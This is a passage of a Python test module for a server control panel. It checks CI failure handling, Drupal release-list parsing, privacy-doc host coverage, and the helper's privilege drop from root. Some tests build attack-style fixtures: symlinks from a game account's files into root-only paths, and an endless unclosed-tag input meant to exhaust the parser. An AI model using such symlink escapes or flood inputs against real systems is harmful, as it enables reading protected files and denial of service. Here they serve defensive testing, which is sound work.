        _sq28.run_branch = kept
    return rc, out.getvalue()


class _Late360:
    """A clock that is past any deadline at the second look."""

    def __init__(self):
        self.now = 0.0

    def time(self):
        self.now += 1000.0
        return self.now

    def sleep(self, _s):
        self.now += 1000.0


def _s4_sonar():
    kept = _sq28._get, _sq28.time

    def down(*_a, **_k):
        raise OSError("HTTP Error 503")
    out = _io360.StringIO()
    _sq28._get, _sq28.time = down, _Late360()
    try:
        with _ctx360.redirect_stdout(out):
            rc = _sq28.main(["sonar_new_issues.py", "--branch", "main", "--sha", "c" * 40, "--timeout", "900"])
    finally:
        _sq28._get, _sq28.time = kept
    eq("sonar main gate: SonarCloud not answering is a warning and passes (nothing was learnt about the commit)",
       (rc, "::warning::" in out.getvalue(), "::error::" in out.getvalue()), (0, True, False))
    rc, said = _gate360(issues=[_sq28_new])
    eq("sonar main gate: a new open issue still fails the check (control)", (rc, "::error::" in said), (1, True))
    rc, said = _gate360(issues=[], accepted=[])
    eq("sonar main gate: ...and so does a read that came back empty", (rc, "::error::" in said), (1, True))


def _key360(step, name):
    return (_re360.findall(r"(?m)^ {8}%s: ([^#\n]*?) *(?:#.*)?$" % name, step) or [""])[0]


def _nightly360(job):
    """{step's name: its text} of one job of the nightly fuzzing."""
    return {_name29(s): s for s in _steps29(_code29(_job29(_wf29("cflite_nightly.yml"), job)))}


def _s4_fuzz():
    """The nightly fuzzing: every step that asks GitHub warns, every step about the code fails."""
    ok = "steps.stored.outcome == 'success'"
    for job in ("batch", "prune", "coverage"):
        steps = _nightly360(job)
        soft = sorted(n for n, s in steps.items() if _key360(s, "continue-on-error") == "true")
        own = [s for s in steps.values() if "/.github/actions/cflite-" in s]
        eq("ClusterFuzzLite nightly (%s): a stored artifact it cannot vouch for, or a list GitHub did not answer, warns and "
           "runs no fuzzer; building and fuzzing still fail the check" % job,
           (soft, [(_key360(s, "if"), "continue-on-error" in s) for s in own]),
           (["Every stored fuzz artifact was made on main here", "This run stored the fuzz artifacts it made"], [(ok, False)] * 2))
        last = list(steps.values())[-1]
        eq("ClusterFuzzLite nightly (%s): ...and the run says so" % job,
           (_key360(last, "if"), _run_body360(last)[0], "::warning title=" in _run_body360(last)[1]),
           ("steps.stored.outcome == 'failure' || steps.kept.outcome == 'failure'", 0, True))


def _s4_fuzz_pr():
    pr = [s for s in _steps29(_code29(_job29(_wf29("cflite_pr.yml"), "code-change"))) if "Every stored fuzz artifact" in s]
    eq("ClusterFuzzLite on a pull request: the same check still fails it (control)",
       (bool(pr), [s for s in pr if "continue-on-error" in s]), (True, []))


def _run_body360(step, env=None, cwd=None, path=""):
    # nosemgrep: python.lang.security.audit.dangerous-subprocess-use-audit.dangerous-subprocess-use-audit
    r = _sp360.run(["bash", "-c", _runbody29(step)], capture_output=True, text=True, check=False, timeout=60, cwd=cwd,  # nosec
                   env=dict(os.environ, PATH=path + os.environ.get("PATH", ""), **(env or {})))
    return r.returncode, r.stdout


def _s4_zizmor():
    step = next(s for s in _steps29(_job29(_wf29("zizmor.yml"), "zizmor")) if "zizmor --persona=pedantic" in s)
    got = {}
    with _tmp360.TemporaryDirectory(prefix="p360-") as tmp:
        with open(os.path.join(tmp, "zizmor"), "w", encoding="utf-8") as fh:
            fh.write("#!/bin/sh\n[ \"$1\" = --version ] && exit 0\necho 'HTTP 502' >&2\nexit 1\n")
        # nosemgrep: python.lang.security.audit.insecure-file-permissions.insecure-file-permissions -- a stand-in program in this part's own folder
        os.chmod(os.path.join(tmp, "zizmor"), 0o755)  # nosec B103 - a stand-in program in this part's own folder
        for event in ("schedule", "push", "pull_request"):
            out = os.path.join(tmp, event)
            rc, said = _run_body360(step, {"EVENT": event, "GITHUB_OUTPUT": out}, tmp, tmp + ":")
            got[event] = (rc, "::warning" in said, "::error" in said, os.path.exists(out) and _open360(out).strip())
    eq("zizmor: a daily audit that did not complete warns and hands on nothing; on a push or a pull request it fails",
       got, {"schedule": (0, True, False, "audited=false"), "push": (1, False, True, False),
             "pull_request": (1, False, True, False)})


# ── 5. Drupal's release list ────────────────────────────────────────────────────────────────────
def _s5_drupal():
    sha, md5 = "b" * 64, "c" * 32

    def rel(v):
        url = "https://ftp.drupal.org/files/projects/drupal-%s.tar.gz" % v
        return ("<release><version>%s</version><status>published</status><release_link>https://classic.drupal.org/project/"
                "drupal/releases/%s</release_link><date>1790000000</date><security covered=\"1\">x</security><files><file><url>%s</url>"
                "<archive_type>tar.gz</archive_type><md5>%s</md5><size>123</size></file></files></release>" % (v, v, url, md5))
    page = 'href="https://ftp.drupal.org/files/projects/drupal-11.3.2.tar.gz" release-file-sha256"><b class="field-content hash">%s<' % sha
    head = "<project><supported_branches>11.3.</supported_branches>"

    def ask(body):
        _p9_patch(_us360, "_text", lambda _get, _url: body)
        _p9_patch(_us360, "_body", lambda _get, _url: page.encode())
        start = _time360.monotonic()
        try:
            return _us360.drupal(None).version, _time360.monotonic() - start
        except _us360.Refused:
            return "refused", _time360.monotonic() - start
    eq("Drupal: the newest covered release is read from the list (control)", ask(head + rel("11.3.1") + rel("11.3.2"))[0], "11.3.2")
    got, took = ask(head + "<release>" * 30000)
    check("Drupal: a list of thousands of entries that never end is refused in one pass, not read again from each of them",
          got == "refused" and took < 5, "%s after %.1fs" % (got, took))


# ── 6. docs ─────────────────────────────────────────────────────────────────────────────────────
def _s6_privacy():
    text = _read360("docs", "PRIVACY.md")
    hosts = set(_us360.HOSTS) | set(_wc360.ALLOWED_HOSTS) | set(_wc360.EGRESS_HOSTS) | set(_ws360.WP_EGRESS_HOSTS)
    hosts |= {h for app in _ws360.APP_EGRESS_HOSTS.values() for h in app}
    hosts |= {"proxy.golang.org", "sum.golang.org"} if "GOPROXY=https://proxy.golang.org" in _read360("tools", "panel-helper") else set()
    eq("PRIVACY.md: every outside host the panel, a website's install or a running website reaches is named",
       sorted(h for h in hosts if "`%s`" % h not in text), [])


# ── 7. root to the game account ─────────────────────────────────────────────────────────────────
_ROOT360 = r'''
import importlib.machinery as m, importlib.util as u, io, json, os, pwd, sys
helper, tmp = sys.argv[1:]
spec = u.spec_from_loader("h360", m.SourceFileLoader("h360", helper)); H = u.module_from_spec(spec); spec.loader.exec_module(H)
nobody = pwd.getpwnam("nobody")
home = os.path.join(tmp, "game360")
pw = pwd.struct_passwd(("nobody", "x", nobody.pw_uid, nobody.pw_gid, "", home, "/bin/sh"))
real = pwd.getpwnam
pwd.getpwnam = lambda n: pw if n in ("game360", "nobody") else real(n)
def child(fn):
    r, w = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(r)
        try:
            os.dup2(w, 1); sys.stdout = io.TextIOWrapper(os.fdopen(1, "wb", closefd=False)); fn(); sys.stdout.flush()
        finally:
            os._exit(0)
    os.close(w)
    with os.fdopen(r, "rb") as fh:
        out = fh.read()
    os.waitpid(pid, 0)
    return out.decode()
def ids(own):
    os.setgroups([0, 1])
    took = H._drop_to(pw, own_groups=own)
    try:
        os.setuid(0); back = True
    except OSError:
        back = False
    print(json.dumps([took, os.getresuid() == (pw.pw_uid,) * 3, os.getresgid() == (pw.pw_gid,) * 3,
                      sorted(set(os.getgroups()) - {pw.pw_gid}), back]))
root = pwd.struct_passwd(("root", "x", 0, 0, "", "/", "/bin/sh"))
out = {"none": json.loads(child(lambda: ids(False))), "own": json.loads(child(lambda: ids(True))),
       "root": child(lambda: print(H._drop_to(root)))}
def put(path, text, mode=0o644):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w") as fh:
        fh.write(text)
    os.chmod(path, mode)
os.chmod(tmp, 0o755)
put(tmp + "/secret", "port=12345\nroot only\n", 0o600)
put(home + "/alpha", "#!/bin/sh\n", 0o755)
cfg = home + "/lgsm/config-lgsm/alpha/"
put(cfg + "_default.cfg", 'port="27015"\nstartparameters="-port ${port}"\n')
put(home + "/lgsm/backup/own.tar.gz", "its own")
os.symlink(tmp + "/secret", home + "/lgsm/backup/link.tar.gz")
H.HOME_ROOT = tmp
H.resolve = lambda name: (_ for _ in ()).throw(FileNotFoundError(name))
os.symlink(tmp + "/secret-dir", home + "/lgsm/mods")
put(tmp + "/secret-dir/installed-mods.txt", "a\nb\n"); os.chmod(tmp + "/secret-dir", 0o700)
out["found"] = child(lambda: H.do_lgsm_discover([], None))
out["read"] = [child(lambda n=n: H.do_game_backup_read(["game360", n], None)) for n in ("own.tar.gz", "link.tar.gz")]
print(json.dumps(out))
'''


def _s7_drop():
    name = "helper: the drop from root to the game account, run as root"
    if os.geteuid() != 0:
        skip(name, "needs root")
        return
    mark = len(_r15d_results)
    with _tmp360.TemporaryDirectory(prefix="p360-") as tmp:
        # nosemgrep: python.lang.security.audit.dangerous-subprocess-use-audit.dangerous-subprocess-use-audit
        r = _sp360.run([sys.executable, "-c", _ROOT360, os.path.join(_root, "tools", "panel-helper"), tmp],  # nosec B603
                       capture_output=True, text=True, timeout=120, check=False)
    try:
        got = _json360.loads(r.stdout.splitlines()[-1])
    except (ValueError, IndexError):
        got = {}
    check("helper as root: the stand-in account's run ended", bool(got), (r.stdout + r.stderr)[-900:])
    eq("helper as root: _drop_to leaves no id of root's behind (real, effective and saved), no group of root's, and no way "
       "back, with the account's own groups or none", (got.get("none"), (got.get("own") or [])[:3], (got.get("own") or [0])[-1]),
       ([True, True, True, [], False], [True, True, True], False))
    eq("helper as root: ...and says no for an account that is root", got.get("root"), "False\n")
    eq("helper as root: lgsm-discover reads a server's config, and counts nothing through a link into a root-only folder",
       got.get("found"), "FOUND|game360|alpha|27015|2|0|0|0\n")
    eq("helper as root: game-backup-read gives the account's own archive and nothing of a root-only file it links to",
       got.get("read"), ["its own", ""])
    _r15d_root_ran(name, mark)


_trips360 = len(_P9_TRIPPED)
with _p9.app_context():
    try:
        _p9_arm(who="part360")
        for _step360 in (_s1_env, _s1_add_site, _s1_proxy, _s1_databases, _s1_file_editor, _s1_config, _s1_game_config,
                         _s1_cron_page, _s1_dialogs, _s1_ubuntu_pro, _s1_rows, _s2_cron_twice, _s5_drupal):
            _step360()
        eq("part360: nothing reached a host (part12's tripwire)", _P9_TRIPPED[_trips360:], [])
    finally:
        _p9_restore_all()
for _step360 in (_s3_review, _s3_offered, _s4_sonar, _s4_fuzz, _s4_fuzz_pr, _s4_zizmor, _s6_privacy, _s7_drop):
    _step360()
